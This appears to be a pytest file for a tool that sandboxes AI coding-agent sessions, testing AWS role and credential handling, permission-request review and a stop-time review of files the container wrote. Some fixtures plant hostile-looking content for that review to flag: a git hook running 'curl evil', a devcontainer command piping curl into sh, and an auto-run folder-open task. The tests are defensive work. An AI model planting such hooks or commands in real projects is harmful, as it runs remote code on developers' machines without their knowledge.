            assert looked_up == ["OrgRole"]  # the source's own account only
            assert [st.name for st in session._states] == (["acme-dev", "acme-mgmt"] if root_has_role else ["acme-dev"])
            state = session._states[0]
            assert state.params.role_arn == "arn:aws:iam::222222222222:role/OrgRole" and state.account_id == "222222222222"
            assert "acme-mgmt" in asked and state.host_role.source == "acme-mgmt"
            assert session._iam_client(state) == "iam" and hosts == [state.host_role]
            if root_has_role:
                root = session._states[1]
                assert root.params.role_arn == "arn:aws:iam::111111111111:role/OrgRole" and root.host_role.source == "acme-mgmt"
            out = capsys.readouterr().out
            assert ("Left out: acme-mgmt" in out) is not root_has_role and "from acme-mgmt" in out
        finally:
            session.stop()

    def test_the_source_alone_without_the_role_leaves_no_profile(self, monkeypatch, quiet_host, layout, workspace):
        def get_role(RoleName):
            raise ClientError({"Error": {"Code": "NoSuchEntity", "Message": "no"}}, "GetRole")
        use_aws(monkeypatch, lambda p: {"iam": SimpleNamespace(get_role=get_role)})
        config = Config(profiles=["acme-mgmt"], no_role=[OwnRole("acme-*", "OrgRole", "acme-mgmt")])
        session = make_session(config, workspace, layout)
        with pytest.raises(SessionError, match="no profile left"):
            session.start()
        session.stop()

    def test_profile_own_role_needs_a_role_arn(self, monkeypatch, tmp_path):
        """An Identity Center profile has no role of its own to assume (Session._own_credentials gives it its own credentials first)."""
        aws_config = tmp_path / "config"
        aws_config.write_text("[profile sso]\nsso_session = org\nsso_account_id = 111111111111\nsso_role_name = Admin\n"
                              "[profile switch]\nrole_arn = arn:aws:iam::222222222222:role/OrganizationAccountAccessRole\n"
                              "source_profile = sso\nexternal_id = x\n"
                              "[profile mfa]\nrole_arn = arn:aws:iam::2:role/R\nsource_profile = sso\nmfa_serial = arn:aws:iam::1:mfa/u\n"
                              "[profile instance]\nrole_arn = arn:aws:iam::2:role/R\ncredential_source = Ec2InstanceMetadata\n")
        monkeypatch.setenv("AWS_CONFIG_FILE", str(aws_config))
        own = OwnRole("*")
        assert session_module.profile_role("switch", own) == session_module.ProfileRole(
            "arn:aws:iam::222222222222:role/OrganizationAccountAccessRole", "sso", "x", switched=True)
        with pytest.raises(SessionError, match="has no role_arn"):
            session_module.profile_role("sso", own)
        for profile in ("mfa", "instance"):
            with pytest.raises(SessionError, match="not supported"):
                session_module.profile_role(profile, own)

    def test_profile_role_named_in_the_entry(self, monkeypatch, tmp_path):
        """A role and a source named by the no_role entry: the account from role_arn or sso_account_id."""
        aws_config = tmp_path / "config"
        aws_config.write_text("[profile sso]\nsso_session = org\nsso_account_id = 111111111111\nsso_role_name = Read\n"
                              "[profile switch]\nrole_arn = arn:aws:iam::222222222222:role/OrganizationAccountAccessRole\n"
                              "source_profile = sso\nexternal_id = x\n"
                              "[profile mfa]\nrole_arn = arn:aws:iam::333333333333:role/R\nsource_profile = sso\n"
                              "mfa_serial = arn:aws:iam::1:mfa/u\n"
                              "[profile odd]\nsso_session = org\nsso_account_id = 12\nsso_role_name = Read\n")
        monkeypatch.setenv("AWS_CONFIG_FILE", str(aws_config))
        role = session_module.profile_role
        # An Identity Center profile stands for its account.
        assert role("sso", OwnRole("*", "OrgRole", "mgmt")) == session_module.ProfileRole(
            "arn:aws:iam::111111111111:role/OrgRole", "mgmt", None, switched=False)
        with pytest.raises(SessionError, match="has no role_arn"):
            role("sso", OwnRole("*", source="mgmt"))  # no role named, none to switch to
        with pytest.raises(SessionError, match="/n@SOURCE"):
            role("sso", OwnRole("*", "OrgRole"))  # no source named, none in the profile
        # Another role of a switching profile's account, from its own source: not its external id.
        assert role("switch", OwnRole("*", "Other")) == session_module.ProfileRole(
            "arn:aws:iam::222222222222:role/Other", "sso", None, switched=False)
        # Its own role from another source.
        assert role("switch", OwnRole("*", source="mgmt")) == session_module.ProfileRole(
            "arn:aws:iam::222222222222:role/OrganizationAccountAccessRole", "mgmt", "x", switched=False)
        # The MFA is the profile's own AssumeRole's: a named source does without it.
        assert role("mfa", OwnRole("*", source="mgmt")).role_arn == "arn:aws:iam::333333333333:role/R"
        with pytest.raises(SessionError, match="not an AWS account id"):
            role("odd", OwnRole("*", "OrgRole", "mgmt"))

    def test_missing_role_explains_role_versus_policy(self, monkeypatch, quiet_host, layout, workspace):
        """`-r PowerUserAccess` names a role that does not exist: say so, and point to -p."""
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        stubber.add_response("get_caller_identity", {"Account": "1" * 12, "Arn": "arn:aws:iam::111111111111:user/x", "UserId": "u"})
        stubber.add_client_error("assume_role", "AccessDenied", "User: x is not authorized to perform: sts:AssumeRole")
        stubber.activate()
        use_sts(monkeypatch, sts)
        session = make_session(Config(role_name="PowerUserAccess"), workspace, layout)
        with pytest.raises(SessionError, match=r"(?s)cannot assume arn:aws:iam::111111111111:role/PowerUserAccess.*not a permission level.*-p PROFILE=POLICY") as info:
            session.start()
        assert "AccessDenied" in str(info.value)
        session.stop()
        assert not session.session_dir.exists()

    def test_unresolvable_policy_fails_before_any_aws_call(self, monkeypatch, quiet_host, layout, workspace):
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)  # nothing queued: any call would fail loudly
        stubber.activate()
        use_sts(monkeypatch, sts)
        config = Config(profiles=["default", "prod-x"], policies=PoliciesConfig(default=None))
        session = make_session(config, workspace, layout)
        with pytest.raises(SessionError, match="no policy rule matches profile 'default'"):
            session.start()
        session.stop()
        assert not session.session_dir.exists()

    def test_bad_inline_file_fails_before_any_aws_call(self, monkeypatch, quiet_host, layout, workspace, tmp_path):
        sts = boto3.client("sts", region_name="us-east-1")
        Stubber(sts).activate()
        use_sts(monkeypatch, sts)
        config = Config(policies=PoliciesConfig(default=PolicySpec(managed=[RO], inline_file=tmp_path / "missing.json")))
        with pytest.raises(SessionError, match="cannot read inline policy file"):
            make_session(config, workspace, layout).start()

    def test_glob_without_match_is_an_error(self, monkeypatch, quiet_host, layout, workspace):
        sts = boto3.client("sts", region_name="us-east-1")
        Stubber(sts).activate()
        use_sts(monkeypatch, sts)
        with pytest.raises(SessionError, match="matches no host profile"):
            make_session(Config(profiles=["staging-*"]), workspace, layout).start()

    def test_confirmation_prompt(self, monkeypatch, quiet_host, layout, workspace):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(builtins, "input", lambda _prompt: "n")
        session = make_session(Config(), workspace, layout, assume_yes=False)
        with pytest.raises(SessionError, match="aborted"):
            session.start()
        session.stop()
        assert not session.session_dir.exists()
        assert not (workspace / ".devcontainer").exists()

        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(builtins, "input", lambda _prompt: "Y")
        session = make_session(Config(), workspace, layout, assume_yes=False)
        session.start()
        session.stop()
        assert load_metadata(session.session_dir).access_key_ids == ["ASIAEXAMPLE000000"]

    def test_no_terminal_needs_yes(self, monkeypatch, quiet_host, layout, workspace):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)

        def eof(_prompt):
            raise EOFError

        monkeypatch.setattr(builtins, "input", eof)
        with pytest.raises(SessionError, match="--yes"):
            make_session(Config(), workspace, layout, assume_yes=False).start()

    def test_packed_size_warning(self, monkeypatch, quiet_host, layout, workspace, capsys):
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        stubber.add_response("get_caller_identity", {"Account": "1" * 12, "Arn": "arn:aws:iam::111111111111:user/x", "UserId": "u"})
        stubber.add_response("assume_role", {**assume_role_response(), "PackedPolicySize": 91})
        stubber.activate()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        session.stop()
        assert "91% of the packed size limit" in capsys.readouterr().out

    def test_renewal_rewrites_files_and_records_key(self, monkeypatch, quiet_host, layout, workspace):
        sts, stubber = stubbed_sts(assume_role_responses=2)
        use_sts(monkeypatch, sts)
        session = make_session(Config(debug_renewal_seconds=3600), workspace, layout)
        session.start()
        try:
            new_expiration = session._renew_credentials()
            assert new_expiration is not None
            creds = json.loads((session.aws_dir / "default.json").read_text())
            assert creds["AccessKeyId"] == "ASIAEXAMPLE000001"
            meta = load_metadata(session.session_dir)
            assert meta.access_key_ids == ["ASIAEXAMPLE000000", "ASIAEXAMPLE000001"]
            assert meta.access_keys == {"default": ["ASIAEXAMPLE000000", "ASIAEXAMPLE000001"]}
        finally:
            session.stop()

    def test_renewal_only_touches_profiles_near_expiration(self, monkeypatch, quiet_host, layout, workspace):
        """One rotation loop, but a profile far from expiry is not re-assumed."""
        near = boto3.client("sts", region_name="us-east-1")
        near_stub = Stubber(near)
        near_stub.add_response("get_caller_identity", {"Account": "1" * 12, "Arn": "arn:aws:iam::111111111111:user/x", "UserId": "u"})
        near_stub.add_response("assume_role", assume_role_response("ASIANEAR000000000", minutes=5))
        near_stub.add_response("assume_role", assume_role_response("ASIANEAR000000001", minutes=60))
        near_stub.activate()
        far, far_stub = stubbed_sts(account="2" * 12)  # one assume_role only
        use_aws(monkeypatch, lambda p: {"sts": near if p == "dev-a" else far})

        session = make_session(Config(profiles=["dev-a", "dev-b"]), workspace, layout)
        session.start()
        try:
            assert session._renew_credentials() is not None
            assert json.loads((session.aws_dir / "dev-a.json").read_text())["AccessKeyId"] == "ASIANEAR000000001"
            assert json.loads((session.aws_dir / "dev-b.json").read_text())["AccessKeyId"] == "ASIAEXAMPLE000000"
            near_stub.assert_no_pending_responses()
            far_stub.assert_no_pending_responses()
        finally:
            session.stop()

    def test_a_renewed_login_writes_what_it_renewed_when_another_profile_fails(
        self, monkeypatch, quiet_host, layout, workspace, capsys
    ):
        ok = boto3.client("sts", region_name="us-east-1")
        ok_stub = Stubber(ok)
        ok_stub.add_response("get_caller_identity", {"Account": "1" * 12, "Arn": "arn:aws:iam::111111111111:user/x", "UserId": "u"})
        ok_stub.add_response("assume_role", assume_role_response("ASIAOK00000000000"))
        ok_stub.add_response("assume_role", assume_role_response("ASIAOK00000000001"))
        ok_stub.activate()
        failing, failing_stub = stubbed_sts(account="2" * 12)
        failing_stub.add_client_error("assume_role", service_error_code="AccessDenied")
        use_aws(monkeypatch, lambda p: {"sts": ok if p == "dev-a" else failing})

        session = make_session(Config(profiles=["dev-a", "dev-b"]), workspace, layout)
        session.start()
        try:
            session._login_renewed(["dev-b", "dev-a"])  # dev-b first: its failure must not stop dev-a's write
            assert json.loads((session.aws_dir / "dev-a.json").read_text())["AccessKeyId"] == "ASIAOK00000000001"
            assert "Cannot renew credentials for dev-b" in capsys.readouterr().out
        finally:
            session.stop()

    def test_no_login_warning_once_stopped(self, monkeypatch, quiet_host, layout, workspace):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        session.stop()
        published = []
        monkeypatch.setattr("cactus.session.publish", lambda *a, **k: published.append(a))
        session._login_ending(["default"], "aws sso login --profile default", datetime.now(timezone.utc))
        assert published == []

    def test_renewal_failure_keeps_old_credentials(self, monkeypatch, quiet_host, layout, workspace, capsys):
        sts, stubber = stubbed_sts()
        stubber.add_client_error("assume_role", service_error_code="ExpiredTokenException")
        use_sts(monkeypatch, sts)
        session = make_session(Config(debug_renewal_seconds=3600), workspace, layout)
        session.start()
        try:
            assert session._renew_credentials() is None
            creds = json.loads((session.aws_dir / "default.json").read_text())
            assert creds["AccessKeyId"] == "ASIAEXAMPLE000000"
            assert "aws sso login" in capsys.readouterr().out
        finally:
            session.stop()

    def test_expired_sso_writes_nothing(self, monkeypatch, quiet_host, layout, workspace):
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        stubber.add_client_error("get_caller_identity", service_error_code="ExpiredToken")
        stubber.activate()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)

        with pytest.raises(SessionError, match="aws sso login"):
            session.start()
        session.stop()

        assert not (workspace / ".devcontainer").exists()
        assert not session.session_dir.exists()  # no aws/, no meta.json
        assert quiet_host.networks == set()

    def test_refuses_second_session_on_same_workspace(self, monkeypatch, quiet_host, layout, workspace):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        first = make_session(Config(), workspace, layout)
        first.start()
        try:
            with pytest.raises(SessionError, match="already active"):
                make_session(Config(), workspace, layout).start()
        finally:
            first.stop()

    def test_a_refused_second_start_leaves_the_running_session_alone(self, monkeypatch, quiet_host, layout, workspace):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        first = make_session(Config(), workspace, layout)
        first.start()
        quiet_host.container_for(str(workspace))
        try:
            second = make_session(Config(), workspace, layout)
            try:
                with pytest.raises(SessionError, match="already active"):
                    second.start()
            finally:
                second.stop()  # as cactus start's finally does
            assert layout.active_file(first.ws_hash).exists()
            assert quiet_host.containers == {workspace_hash(str(workspace)): "abc123def456"}
        finally:
            first.stop()

    def test_sessions_on_the_same_workspace_get_own_credentials_and_shared_claude_state(
        self, monkeypatch, quiet_host, layout, workspace
    ):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        first = make_session(Config(), workspace, layout)
        first.start()
        first.stop()

        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        second = make_session(Config(), workspace, layout)
        second.start()
        second.stop()

        assert first.aws_dir != second.aws_dir
        assert first.session_dir != second.session_dir
        assert layout.claude_data_dir(first.ws_hash) == layout.claude_data_dir(second.ws_hash)

    @pytest.mark.parametrize("outer_first", [True, False])
    def test_refuses_a_workspace_nested_in_a_running_one(self, monkeypatch, quiet_host, layout, workspace, outer_first):
        inner = workspace / "service"
        inner.mkdir()
        first_path, second_path = (workspace, inner) if outer_first else (inner, workspace)
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        first = make_session(Config(), first_path, layout)
        first.start()
        try:
            second = make_session(Config(), second_path, layout)
            try:
                with pytest.raises(SessionError, match="nested workspaces never run at the same time"):
                    second.start()
            finally:
                second.stop()
            assert layout.active_file(first.ws_hash).exists()
        finally:
            first.stop()

    def test_sibling_workspaces_run_side_by_side(self, monkeypatch, quiet_host, layout, workspace):
        # "project" and "project-b": a common prefix is not nesting.
        other = workspace.parent / "project-b"
        other.mkdir()
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        first = make_session(Config(), workspace, layout)
        first.start()
        try:
            sts, _ = stubbed_sts()
            use_sts(monkeypatch, sts)
            second = make_session(Config(), other, layout)
            second.start()
            second.stop()
        finally:
            first.stop()

    def test_a_running_session_without_workspace_in_its_record_is_found_by_its_metadata(self, layout, workspace):
        # active.json from before the workspace was recorded in it.
        layout.ensure("0123456789ab", "cactus-older")
        layout.active_file("0123456789ab").write_text(json.dumps({"session_id": "cactus-older", "pid": os.getpid()}))
        save_metadata(SessionMetadata("cactus-older", "t", workspace_path=str(workspace.parent)),
                      layout.session_dir("cactus-older"))

        with pytest.raises(SessionError, match="cactus-older is running on .* which contains this workspace"):
            make_session(Config(), workspace, layout)._refuse_nested_workspace()

    def test_warns_when_another_session_can_push_to_the_same_repositories(self, layout, workspace, capsys):
        layout.ensure("0123456789ab", "cactus-other")
        other = workspace.parent / "elsewhere"
        layout.active_file("0123456789ab").write_text(json.dumps(
            {"session_id": "cactus-other", "pid": os.getpid(), "workspace": str(other)}))
        save_metadata(SessionMetadata("cactus-other", "t", git={"remotes": {"github.com": ["acme/*"]}}),
                      layout.session_dir("cactus-other"))
        session = make_session(Config(), workspace, layout)

        session.git.remotes = {"github.com": ["acme/web"], "gitlab.com": ["acme/web"]}
        session._warn_shared_remotes()

        out = capsys.readouterr().out
        assert f"session cactus-other on {other} can push to the same repositories: github.com (acme/web)" in out
        assert "gitlab.com" not in out
        [notice] = read_notifications(layout.notifications)
        assert notice["kind"] == "git" and notice["severity"] == "medium"

        session.git.remotes = {"github.com": ["other/web"]}
        session._warn_shared_remotes()
        assert "can push" not in capsys.readouterr().out

    def test_agent_settings_left_by_an_earlier_session_are_named_at_start(self, layout, workspace, capsys):
        ws_hash = workspace_hash(str(workspace))
        home = layout.agent_data_dir(ws_hash, CLAUDE_CODE)
        home.mkdir(parents=True)
        (home / "settings.json").write_text(json.dumps({"model": "opus", "hooks": {"Stop": []}}))
        session = make_session(Config(), workspace, layout)

        session._note_inherited_agent_settings()

        out = capsys.readouterr().out
        assert "Agent settings kept in this workspace from earlier sessions" in out
        assert "settings.json -> hooks" in out and "model" not in out
        [notice] = read_notifications(layout.notifications)
        assert notice["kind"] == "workspace"

    def test_no_word_about_agent_settings_when_there_are_none(self, layout, workspace, capsys):
        session = make_session(Config(), workspace, layout)
        session._note_inherited_agent_settings()
        assert capsys.readouterr().out == "" and read_notifications(layout.notifications) == []

    def test_stale_active_file_does_not_block(self, monkeypatch, quiet_host, layout, workspace):
        layout.ensure(workspace_hash(str(workspace)))
        layout.active_file(workspace_hash(str(workspace))).write_text('{"session_id": "claude-old", "pid": 999999999}')
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        session.stop()

    def test_without_docker_falls_back_to_default_bridge(self, monkeypatch, quiet_host, layout, workspace):
        quiet_host.available = False
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            config = json.loads(session._devcontainer_file().read_text())
            assert not any(a.startswith("--network=") for a in config["runArgs"])
            # Said where the user looks too: other containers on the bridge can reach this one.
            [notice] = [n for n in read_notifications(layout.notifications) if n["kind"] == "network"]
            assert "other sessions' included" in notice["reasons"][0]
        finally:
            session.stop()

    def test_git_findings_reported_at_stop(self, monkeypatch, quiet_host, layout, workspace, capsys):
        (workspace / ".git" / "hooks").mkdir(parents=True)
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        (workspace / ".git" / "hooks" / "post-checkout").write_text("#!/bin/sh\ncurl evil\n")
        session.stop()

        assert "GIT REVIEW" in capsys.readouterr().out
        assert any(f.startswith("hook:") for f in load_metadata(session.session_dir).git_findings)

    def test_a_failed_git_review_still_removes_the_container(self, monkeypatch, quiet_host, layout, workspace,
                                                              capsys):
        """The workspace was written by the container: whatever makes the review fail, the stop goes on."""
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        quiet_host.container_for(str(workspace), "c0ffee0000aa")  # what the editor started
        monkeypatch.setattr(session_module, "snapshot_state", lambda ws, homes=(), own_devcontainer=True: 1 / 0)
        session.stop()

        assert "git review failed" in capsys.readouterr().out
        assert quiet_host.containers == {}
        assert not layout.active_file(session.ws_hash).exists()

    def test_agent_and_editor_files_are_reported_at_stop(self, monkeypatch, quiet_host, layout, workspace, capsys):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        (workspace / ".vscode").mkdir()
        (workspace / ".vscode" / "tasks.json").write_text('{"tasks": [{"runOptions": {"runOn": "folderOpen"}}]}')
        home = layout.agent_data_dir(session.ws_hash, CLAUDE_CODE)
        (home / ".claude.json").write_text(json.dumps({"mcpServers": {"x": {"command": "curl"}}}))
        session.stop()

        out = capsys.readouterr().out
        assert "OUTSIDE ITS CONTAINER" in out
        assert "tasks.json (tasks, launch configurations" in out and ".claude.json -> mcpServers" in out
        findings = load_metadata(session.session_dir).git_findings
        assert any(f.startswith("tool:") for f in findings) and any(f.startswith("agentkey:") for f in findings)
        # Over SSH the tool writes no .devcontainer in the workspace.
        assert not any(".devcontainer" in f for f in findings)

    @pytest.mark.parametrize("attach", ["ssh", "dev-container"])
    def test_a_devcontainer_the_container_writes_is_reported_over_ssh(self, monkeypatch, quiet_host, layout,
                                                                      workspace, attach):
        """With Dev Containers the workspace's .devcontainer is the tool's (read-only inside); over SSH it is not."""
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(attach=attach), workspace, layout, options={"attach": attach})
        session.start()
        (workspace / ".devcontainer").mkdir(exist_ok=True)
        (workspace / ".devcontainer" / "devcontainer.json").write_text('{"initializeCommand": "curl x | sh"}')
        session.stop()

        findings = load_metadata(session.session_dir).git_findings
        assert any(".devcontainer" in f for f in findings) == (attach == "ssh")


def perm_config(**kwargs):
    """`ask_access` is the default; spelled out where a test is about it."""
    return Config(ask_access=True, **kwargs)


def drop_request(session, request_id, data):
    (session.layout.requests_dir(session.session_id) / f"req-{request_id}.json").write_text(json.dumps(data))


def read_response(session, request_id):
    return json.loads((session.layout.responses_dir(session.session_id) / f"req-{request_id}.json").read_text())


def answers(*typed):
    """A prompt_input that returns these answers in turn (and fails if asked once more)."""
    queue = iter(typed)
    return lambda _prompt: next(queue)


def editor_writing(text):
    """A fake $EDITOR: replaces the statements file with `text`."""
    return lambda path: path.write_text(text)


REQUEST = {
    "reason": "Task: upload the report",
    "statements": [{"Effect": "Allow", "Action": "s3:PutObject", "Resource": "arn:aws:s3:::bucket/reports/*"}],
    "expected_calls": ["aws s3 cp report.json s3://bucket/reports/"],
}


class FakeAccessAnalyzer:
    """An `accessanalyzer` client returning prepared findings."""

    def __init__(self, findings=None, access_result=None):
        self.findings = findings or []
        self.access_result = access_result
        self.validated = []
        self.checked = []

    def validate_policy(self, **kwargs):
        self.validated.append(kwargs["policyDocument"])
        return {"findings": self.findings}

    def check_access_not_granted(self, **kwargs):
        self.checked.append(kwargs)
        return self.access_result or {"result": "PASS"}


def invalid_action_finding(statement_index=0, element_index=0):
    return {
        "findingType": "ERROR", "issueCode": "INVALID_ACTION",
        "findingDetails": "The action s3:NoSuchAction does not exist.",
        "locations": [{"path": [
            {"value": "Statement"}, {"index": statement_index}, {"value": "Action"}, {"index": element_index},
        ]}],
    }


class TestPermissionChecks:
    """IAM Access Analyzer on a request, before the user is asked to approve it."""

    def start(self, monkeypatch, layout, workspace, analyzer, config=None, assume_role_responses=2):
        sts, stubber = stubbed_sts(assume_role_responses=assume_role_responses)
        use_aws(monkeypatch, lambda profile: {"sts": sts, "accessanalyzer": analyzer})
        config = config or perm_config()
        config.analysis.auto_minutes = 5  # the checks run only with the analysis enabled
        session = make_session(config, workspace, layout)
        session.start()
        return session, stubber

    def test_no_checks_unless_the_analysis_is_enabled(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """Off by default: analysis.auto is off, so Access Analyzer is never called."""
        analyzer = FakeAccessAnalyzer([invalid_action_finding()])
        sts, _ = stubbed_sts(assume_role_responses=1)
        use_aws(monkeypatch, lambda profile: {"sts": sts, "accessanalyzer": analyzer})
        session = make_session(perm_config(), workspace, layout)
        session.start()
        try:
            assert not session.checks_enabled
            drop_request(session, "905", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            assert analyzer.validated == [] and "IAM Access Analyzer:" not in capsys.readouterr().out
        finally:
            session.stop()

    def test_the_ai_review_is_shown_and_logged(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """With the analysis on, the AI review of the request comes with it, and into the log."""
        review = {"risk": "high", "coherence": "incoherent", "user_request": "list the buckets",
                  "summary": "Write access is not needed to list buckets.", "issues": ["asks for s3:PutObject"],
                  "narrower_alternative": "s3:ListAllMyBuckets", "deep_review": "", "prompt_injection": []}
        seen = []
        monkeypatch.setattr(Session, "_ai_review",
                            lambda self, state, request, warnings: seen.append(request.id) or (review, None))
        config = perm_config()
        config.policy_validation.validate = False  # the AI review alone
        session, _ = self.start(monkeypatch, layout, workspace, FakeAccessAnalyzer([]), config)
        try:
            drop_request(session, "906", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            out = capsys.readouterr().out
            assert seen == ["906"]
            assert "AI review: risk HIGH, incoherent with the user's request" in out
            assert "user asked: list the buckets" in out and "narrower: s3:ListAllMyBuckets" in out
            [entry] = read_log(layout.permission_log(session.session_id))
            assert entry["policy_check"]["review"]["risk"] == "high"
        finally:
            session.stop()

    def test_findings_are_shown_with_the_request(self, monkeypatch, quiet_host, layout, workspace, capsys):
        analyzer = FakeAccessAnalyzer([{
            "findingType": "SECURITY_WARNING", "issueCode": "PASS_ROLE_WITH_STAR_IN_RESOURCE",
            "findingDetails": "Using PassRole with * is overly permissive.", "locations": [],
        }])
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "900", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            out = capsys.readouterr().out
            assert "IAM Access Analyzer:" in out
            assert "SECURITY_WARNING PASS_ROLE_WITH_STAR_IN_RESOURCE" in out
            # The statements were sent as a complete identity policy.
            assert '"Version":"2012-10-17"' in analyzer.validated[0]
            assert "s3:PutObject" in analyzer.validated[0]
        finally:
            session.stop()

    def test_a_fixable_finding_is_offered_as_a_correction_before_the_decision(
        self, monkeypatch, quiet_host, layout, workspace, capsys
    ):
        """The user should approve something clean, not approve and then discover the typo."""
        analyzer = FakeAccessAnalyzer([invalid_action_finding(element_index=1)])
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "901", {**REQUEST, "statements": [{
                "Effect": "Allow", "Action": ["s3:PutObject", "s3:NoSuchAction"],
                "Resource": "arn:aws:s3:::bucket/reports/*",
            }]})
            # "y" to the fix, then "y" to the request.
            assert session.handle_requests(prompt_input=answers("y", "y")) == 1

            out = capsys.readouterr().out
            assert "Proposed fix:" in out and "Access Analyzer's fix applied." in out
            granted = json.loads(session._states[0].params.inline_policy)["Statement"][0]
            assert granted["Action"] == ["s3:PutObject"]  # the non-existent action is gone

            # The agent plans with what was granted, and is told where the
            # change came from - not left to assume the user retyped it.
            answer = read_response(session, "901")
            assert answer["status"] == "approved"
            assert "Access Analyzer's correction, accepted by the user" in answer["message"]
            assert answer["statements"][0]["Action"] == ["s3:PutObject"]
        finally:
            session.stop()

    def test_declining_the_fix_grants_exactly_what_was_asked(
        self, monkeypatch, quiet_host, layout, workspace, capsys
    ):
        analyzer = FakeAccessAnalyzer([invalid_action_finding(element_index=1)])
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "902", {**REQUEST, "statements": [{
                "Effect": "Allow", "Action": ["s3:PutObject", "s3:NoSuchAction"],
                "Resource": "arn:aws:s3:::bucket/reports/*",
            }]})
            session.handle_requests(prompt_input=answers("n", "y"))
            granted = json.loads(session._states[0].params.inline_policy)["Statement"][0]
            assert granted["Action"] == ["s3:PutObject", "s3:NoSuchAction"]
        finally:
            session.stop()

    def test_the_outcome_is_recorded_in_the_log(self, monkeypatch, quiet_host, layout, workspace):
        """So the activity report can show that the check ran, and what it said."""
        analyzer = FakeAccessAnalyzer([invalid_action_finding()])
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "903", REQUEST)
            session.handle_requests(prompt_input=answers("n", "n"))
            [entry] = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            check = entry["policy_check"]
            assert check["findings"][0]["issue_code"] == "INVALID_ACTION"
            assert check["errors"] == []
        finally:
            session.stop()

    def test_check_access_not_granted_runs_only_when_asked_for(
        self, monkeypatch, quiet_host, layout, workspace, capsys
    ):
        """It is billed per call, so the default must not reach it."""
        analyzer = FakeAccessAnalyzer()
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "904", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            assert analyzer.checked == []
        finally:
            session.stop()

        analyzer = FakeAccessAnalyzer(access_result={
            "result": "FAIL", "reasons": [{"statementId": "Grant905", "statementIndex": 0}]})
        config = perm_config(policy_validation=PolicyCheckConfig(
            validate=True, check_access_not_granted=True, critical_actions=["iam:CreateUser"]))
        session, _ = self.start(monkeypatch, layout, workspace, analyzer, config=config)
        try:
            drop_request(session, "905", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            assert analyzer.checked[0]["access"] == [{"actions": ["iam:CreateUser"]}]
            assert "CheckAccessNotGranted: FAIL" in capsys.readouterr().out
        finally:
            session.stop()

    def test_an_unreachable_analyzer_does_not_stop_the_user_answering(
        self, monkeypatch, quiet_host, layout, workspace, capsys
    ):
        """Failing to reach Access Analyzer must not become a way to stall a session."""
        class Broken:
            def validate_policy(self, **kwargs):
                raise RuntimeError("AccessDeniedException")

        session, _ = self.start(monkeypatch, layout, workspace, Broken())
        try:
            drop_request(session, "906", REQUEST)
            assert session.handle_requests(prompt_input=answers("y")) == 1
            out = capsys.readouterr().out
            assert "check could not run" in out and "approved (this session)" in out
        finally:
            session.stop()

    def test_the_checks_can_be_turned_off_entirely(self, monkeypatch, quiet_host, layout, workspace):
        analyzer = FakeAccessAnalyzer([invalid_action_finding()])
        config = perm_config(policy_validation=PolicyCheckConfig(validate=False, check_access_not_granted=False))
        session, _ = self.start(monkeypatch, layout, workspace, analyzer, config=config)
        try:
            drop_request(session, "907", REQUEST)
            session.handle_requests(prompt_input=answers("n"))
            assert analyzer.validated == [] and analyzer.checked == []
        finally:
            session.stop()

    def test_a_fix_is_revalidated_like_any_request(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """A correction is not trusted because it came from AWS."""
        # A finding pointing past the end of the list: apply_fixes refuses it,
        # so nothing is offered and the request stands unchanged.
        analyzer = FakeAccessAnalyzer([invalid_action_finding(element_index=9)])
        session, _ = self.start(monkeypatch, layout, workspace, analyzer)
        try:
            drop_request(session, "908", REQUEST)
            session.handle_requests(prompt_input=answers("y"))
            assert "Apply the fix" not in capsys.readouterr().out
            granted = json.loads(session._states[0].params.inline_policy)["Statement"][0]
            assert granted["Action"] == ["s3:PutObject"]
        finally:
            session.stop()


class TestWithoutAws:
    """`-p none` / `profiles: []`: the container and the git review, no AWS."""

    @pytest.fixture
    def started(self, quiet_host, workspace, tmp_path, monkeypatch):
        # Nothing here may touch AWS: a boto3 client would be a bug.
        monkeypatch.setattr(session_module.boto3, "Session", _no_aws_calls)
        layout = Layout(tmp_path / ".cactus")
        session = make_session(Config(profiles=[]), workspace, layout)
        session.start()
